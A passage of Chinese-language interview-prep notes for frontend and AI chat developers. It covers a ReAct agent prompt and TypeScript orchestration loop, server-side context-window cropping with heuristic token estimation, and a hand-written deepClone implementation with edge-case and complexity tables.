    H --> I[Final Answer: 北京明天 28°C...]
```

### ReAct Prompt 模板

```typescript
const REACT_SYSTEM_PROMPT = `你是一个能使用工具的助手。严格按以下格式回复：

Thought: <你的推理过程，分析当前信息和下一步计划>
Action: <工具名>[<JSON 参数>]
Observation: <工具返回结果，由系统填充>
... (Thought/Action/Observation 可重复 N 次)
Thought: 我现在知道最终答案了
Final Answer: <给用户的最终回复>

可用工具：
- get_weather(city: string): 查询城市天气
- search_knowledge(query: string): 检索知识库
- calculator(expression: string): 数学计算
`;

interface ReActStep {
  type: 'thought' | 'action' | 'observation' | 'final_answer';
  content: string;
  toolName?: string;
  toolArgs?: Record<string, unknown>;
}
```

### 后端 Orchestrator 实现

```typescript
const ACTION_REGEX = /^Action:\s*(\w+)\[(.*)\]$/s;
const FINAL_ANSWER_REGEX = /^Final Answer:\s*(.+)$/s;

async function reactLoop(
  userQuery: string,
  tools: Map<string, ToolFn>,
  maxSteps = 8,
): Promise<string> {
  const messages: ChatMessage[] = [
    { role: 'system', content: REACT_SYSTEM_PROMPT },
    { role: 'user', content: userQuery },
  ];

  for (let step = 0; step < maxSteps; step++) {
    const response = await llm.chat.completions.create({
      model: 'gpt-4o',
      messages,
      stop: ['Observation:'], // 在 Action 后截断，等工具结果填入
    });

    const text = response.choices[0]!.message.content ?? '';
    messages.push({ role: 'assistant', content: text });

    // 检查是否到达 Final Answer
    const finalMatch = text.match(FINAL_ANSWER_REGEX);
    if (finalMatch) return finalMatch[1]!.trim();

    // 解析 Action
    const actionMatch = text.match(ACTION_REGEX);
    if (!actionMatch) {
      throw new Error(`Invalid ReAct format at step ${step}: ${text}`);
    }

    const [, toolName, argsJson] = actionMatch;
    const toolFn = tools.get(toolName!);
    if (!toolFn) throw new Error(`Unknown tool: ${toolName}`);

    const args = JSON.parse(argsJson!) as Record<string, unknown>;
    const observation = await toolFn(args);

    // 将 Observation 作为 user 消息追加（模拟环境反馈）
    messages.push({
      role: 'user',
      content: `Observation: ${JSON.stringify(observation)}`,
    });
  }

  throw new Error('ReAct loop exceeded max steps');
}
```

### 前端展示 ReAct 推理链

AI 对话项目中，ReAct 的 Thought/Action 应**可视化**给用户：

```typescript
type AgentMessagePhase =
  | { type: 'thinking'; content: string }
  | { type: 'tool_call'; tool: string; args: unknown; status: 'pending' | 'done' }
  | { type: 'tool_result'; content: string }
  | { type: 'answer'; content: string };

function AgentTraceTimeline({ phases }: { phases: AgentMessagePhase[] }) {
  return (
    <div className="agent-trace">
      {phases.map((phase, i) => {
        if (phase.type === 'thinking') {
          return (
            <details key={i} className="thought-block">
              <summary>💭 思考中...</summary>
              <p>{phase.content}</p>
            </details>
          );
        }
        if (phase.type === 'tool_call') {
          return (
            <div key={i} className="tool-call-card">
              🔧 调用 {phase.tool}({JSON.stringify(phase.args)})
              {phase.status === 'pending' && <Spinner />}
            </div>
          );
        }
        // ... 其他 phase 渲染
        return null;
      })}
    </div>
  );
}
```

### ReAct vs 其他范式对比

| 范式 | 特点 | 适用场景 |
|------|------|----------|
| **ReAct** | 显式推理链 + 工具调用 | 多步推理、需要可解释性 |
| **Tool Calling** | 直接 function call，无 Thought | 简单工具调用 |
| **RAG** | 检索增强，无行动循环 | 知识库问答 |
| **Plan-and-Execute** | 先出完整计划再逐步执行 | 长流程任务（写代码、做调研） |

---

## 【AI智能对话项目·面试深挖】Context Token 裁剪与对话窗口管理

### ① 面试官连环提问陷阱

> **Q1：** 你的 AI 对话项目上下文窗口有限，长对话怎么处理的？前端还是后端裁剪？

> **Q2：** 你说"从尾部向前取消息"，那 system prompt 会被裁掉吗？用户设定的角色人设丢了怎么办？

> **Q3：** Token 怎么估算的？为什么不用 tiktoken？估算偏差大会导致什么问题？

> **Q4：** 如果单条消息（比如用户贴了 10 万字的 PDF）就超过窗口上限，你怎么处理？

> **Q5（终极陷阱）：** 裁剪后用户问"你刚才说的第三点是什么"，模型答不上来——这是 bug 还是预期行为？产品层面怎么缓解？

### ② 核心破题方案（结合 `react-llm-Chat` 真实实现）

项目源码 `lib/contextChatCrop.ts` + `app/api/chat/route.ts` 实现了**服务端裁剪**：

**架构分层：**

| 层级 | 职责 | 本项目实现 |
|------|------|-----------|
| 前端 | 展示完整历史（DB 持久化） | Prisma + messageList 全量渲染 |
| 后端 API | 发请求前裁剪到模型窗口 | `cropChatMessagesForApi()` |
| 模型 | 在窗口内生成回复 | OpenAI `chat.completions.create` |

**裁剪算法核心逻辑：**

```typescript
// 1. 计算预算 = 模型上限 - 预留输出 tokens
const budget = Math.max(1024, getModelContextLimit(model) - reservedOutputTokens(model));

// 2. system prompt 优先保留（角色人设不丢）
if (systemMessage && systemTokens <= budget) {
  picked.push(systemMessage);
  used += systemTokens;
}

// 3. 从消息列表尾部向前取，直到 token 预算耗尽
for (let i = apiMessages.length - 1; i >= 0; i--) {
  if (m.role === 'system') continue; // 已处理
  if (used + messageTokens(m) <= budget) {
    picked.push(m);
    used += messageTokens(m);
  } else {
    cropped = true;
    break;
  }
}

// 4. 移除开头的 assistant 消息（保证 user 开头，符合 API 规范）
while (picked[0]?.role === 'assistant') {
  picked.shift();
  cropped = true;
}

// 5. 单条超限：二分截断内容尾部，保留最新文本
function truncateContentToMaxTokens(content, maxTokens) {
  // 二分查找最大 suffix 长度，前缀加 "...[上下文过长，已省略前文]..."
}
```

**启发式 Token 估算（避免浏览器端 wasm 依赖）：**

```typescript
export function estimateTokens(text: string): number {
  const cjk = (text.match(/[\u3400-\u9fff\uf900-\ufaff]/g) ?? []).length;
  const words = (text.match(/[A-Za-z]+(?:'[A-Za-z]+)?/g) ?? []).length;
  const numbers = (text.match(/\d+(?:[.,]\d+)?/g) ?? []).length;
  const others = Math.max(0, text.length - coveredChars);
  return Math.max(1, Math.ceil(cjk + words + numbers + others * 0.5));
}
```

**各模型窗口配置：**

```typescript
const MODEL_CONTEXT_LIMITS = {
  'gpt-3.5-turbo': 16385,
  'gpt-4o-mini': 128000,
  'gpt-4o': 128000,
  'deepseek-r1': 65536,
  default: 8192,
};
```

**产品层缓解"失忆"体验：**

1. **UI 提示**：裁剪发生时 toast "部分早期对话未纳入上下文"
2. **摘要压缩**：被裁掉的消息先做 LLM Summary，以 system 附注形式注入
3. **手动 pin**：用户可标记重要消息"始终保留"
4. **分会话归档**：超长对话自动 fork 新 session

### ③ 满分回答话术（可直接背诵）

> "长对话上下文管理我们采用**服务端裁剪 + 前端全量展示**的分层策略。
>
> 前端 messageList 从 Prisma 拉全量历史供用户浏览；真正发给 LLM 的请求在 Next.js API Route 里调用 `cropChatMessagesForApi` 裁剪。这样用户看到完整聊天记录，但 API 请求体始终控制在模型窗口内。
>
> 裁剪策略三点：**system prompt 优先保留**（用户设定的角色人设不会被裁）；**从尾部向前取**（最近对话优先级最高）；**单条超限二分截断尾部**（保留最新内容，前缀加省略提示）。
>
> Token 估算用纯 JS 启发式（CJK 1 字符 ≈ 1 token，英文单词 ≈ 1 token），没引入 tiktoken wasm——裁剪场景允许 ±10% 误差，目标是'不超窗口'而非精确计费。生产环境若需精确计费可切服务端 tiktoken。
>
> 开发环境裁剪时会打 log `[api/chat] 智能裁剪: { originalCount, kept }`，方便调试。用户反馈'模型忘了之前说的'时，我会解释这是 context window 物理限制，产品侧计划加**历史摘要注入**和**裁剪提示 UI**。"

---

## 【秋招必考手撕题】深拷贝（Deep Clone）

> 今日为**前端核心 API 实现日**（Day 3）。完整实现支持循环引用、Date/RegExp/Map/Set、TypedArray 的深拷贝。

### 题目

实现 `deepClone<T>(value: T, hash?: WeakMap<object, unknown>): T`，要求：

- 基本类型直接返回
- 对象/数组递归拷贝
- 处理循环引用（不栈溢出）
- 支持 `Date`、`RegExp`、`Map`、`Set`
- 可选：支持 `TypedArray`、`ArrayBuffer`

### 完整实现

```typescript
function deepClone<T>(
  value: T,
  hash: WeakMap<object, unknown> = new WeakMap(),
): T {
  // 基本类型 + null + undefined + function（函数通常共享引用）
  if (value === null || typeof value !== 'object') {
    return value;
  }

  // 循环引用检测
  if (hash.has(value as object)) {
    return hash.get(value as object) as T;
  }

  // Date
  if (value instanceof Date) {
    return new Date(value.getTime()) as T;
  }

  // RegExp
  if (value instanceof RegExp) {
    return new RegExp(value.source, value.flags) as T;
  }

  // Map
  if (value instanceof Map) {
    const result = new Map<unknown, unknown>();
    hash.set(value, result);
    value.forEach((v, k) => {
      result.set(deepClone(k, hash), deepClone(v, hash));
    });
    return result as T;
  }

  // Set
  if (value instanceof Set) {
    const result = new Set<unknown>();
    hash.set(value, result);
    value.forEach((v) => {
      result.add(deepClone(v, hash));
    });
    return result as T;
  }

  // ArrayBuffer（拷贝底层内存）
  if (value instanceof ArrayBuffer) {
    const copy = value.slice(0);
    hash.set(value, copy);
    return copy as T;
  }

  // TypedArray（Int8Array, Uint8Array, Float32Array 等）
  if (ArrayBuffer.isView(value) && !(value instanceof DataView)) {
    const Ctor = (value as object).constructor as new (buffer: ArrayBuffer) => T;
    const copy = new Ctor((value as ArrayBufferView).buffer.slice(0));
    hash.set(value as object, copy);
    return copy;
  }

  // 普通对象 / 数组
  const result = (Array.isArray(value)
    ? []
    : Object.create(Object.getPrototypeOf(value))) as T;

  hash.set(value as object, result);

  // 拷贝 Symbol key
  const symKeys = Object.getOwnPropertySymbols(value as object);
  for (const sym of symKeys) {
    (result as Record<symbol, unknown>)[sym] = deepClone(
      (value as Record<symbol, unknown>)[sym],
      hash,
    );
  }

  // 拷贝 string key
  for (const key of Object.keys(value as object)) {
    (result as Record<string, unknown>)[key] = deepClone(
      (value as Record<string, unknown>)[key],
      hash,
    );
  }

  return result;
}
```

### 边界处理提示

| 边界 case | 处理方式 |
|-----------|----------|
| 循环引用 `a.self = a` | `WeakMap` 缓存已拷贝对象，遇重复直接返回 |
| `Date` / `RegExp` | 专用分支，不能走通用对象递归 |
| `Map` key 是对象 | key 也需要 deepClone |
| `函数` / `DOM 节点` | 通常直接返回原引用（深拷贝函数无意义） |
| `undefined` 作为对象 value | `JSON.parse` 会丢失；手动递归可保留 |
| 原型链上的属性 | 只拷贝 own property；如需继承属性用 `for...in` + `hasOwnProperty` |

### 时空复杂度

- **时间**：O(n)，n = 所有可达节点数（每个节点访问一次）
- **空间**：O(n)，递归栈 + WeakMap 缓存（最坏 O(d) 递归深度，d = 树深度）

### 与标准 API 对比

| 方案 | 循环引用 | 特殊类型 | 性能 |
|------|----------|----------|------|
| `JSON.parse(JSON.stringify())` | ❌ 抛错 | ❌ 丢失 Date/RegExp/undefined | 快 |
| `structuredClone()` | ✅ | ✅ 原生支持大部分类型 | 最快（浏览器 C++ 实现） |
| 手写 deepClone | ✅ 可控 | ✅ 按需扩展 | 中 |

### 与 AI 对话项目的关联

Chat 状态快照、撤销/重做、多 tab 同步场景需要深拷贝 messageList：

```typescript
// 错误：浅拷贝导致嵌套对象共享引用
const snapshot = [...messageList]; // message.content 仍共享

// 正确：深拷贝或使用 immutable 更新
const snapshot = deepClone(messageList);

// 生产推荐：immutable 模式替代深拷贝
dispatch({
  type: ActionType.UPDATE_MESSAGE,
  message: { ...msg, content: msg.content + token }, // 只拷贝变更路径
});
```

React 状态管理中，**结构共享（Structural Sharing）** 优于无脑 deepClone——Immer、Redux Toolkit 的 `createSlice` 都是这个思路，O(变更路径长度) 而非 O(整棵树)。

---

